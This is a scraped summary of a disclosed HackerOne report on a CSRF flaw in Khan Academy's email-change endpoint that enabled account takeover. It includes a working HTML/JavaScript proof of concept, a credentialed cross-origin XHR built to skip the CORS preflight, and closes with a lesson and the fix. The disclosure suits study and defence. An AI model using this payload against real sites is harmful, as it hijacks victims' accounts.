# HackerOne #419891 - Khan Academy: CSRF on API endpoint -> account takeovers
Source: https://hackerone.com/reports/419891
Reporter: rlaneth (Rodrigo Laneth) | Disclosed 2019-06-22 | Severity High (7~8.9)
Scraped: 2026-11-29

## Bug
`POST /signup/email` at khanacademy.org lets an AUTHENTICATED user change the email associated with
their account IF the current address is unconfirmed. The endpoint did NOT verify intent: no anti-CSRF
token and no header checks -> CSRF.

## PoC (XHR, withCredentials, form-urlencoded)
```html
<script>
window.addEventListener('load', function(){
  var x = new XMLHttpRequest();
  x.open('POST', 'https://www.khanacademy.org/signup/email', true);
  x.withCredentials = true;                              // ride the session cookie
  x.setRequestHeader('Content-Type','application/x-www-form-urlencoded'); // simple request, no preflight
  x.send('email=' + encodeURIComponent('attacker@rapidlight.io'));
});
</script>
```
Note the `application/x-www-form-urlencoded` content type keeps it a CORS "simple request" (no
preflight), so a cross-origin page can send it with credentials.

## Impact -> ATO
If the target account has an UNCONFIRMED email and the logged-in victim visits the attacker page,
the email is reassociated to the attacker, who then does a password reset -> account takeover.

## Pattern / lesson
An API endpoint is NOT automatically CSRF-safe: a form-urlencoded (or text/plain) XHR with
`withCredentials` forges it cross-origin. Any state-changing API lacking a session-bound token is
CSRF-able. Precondition narrowing (only unconfirmed-email accounts) still rated High because the
outcome is ATO. Fix: anti-CSRF token / custom-header requirement on the endpoint.
```
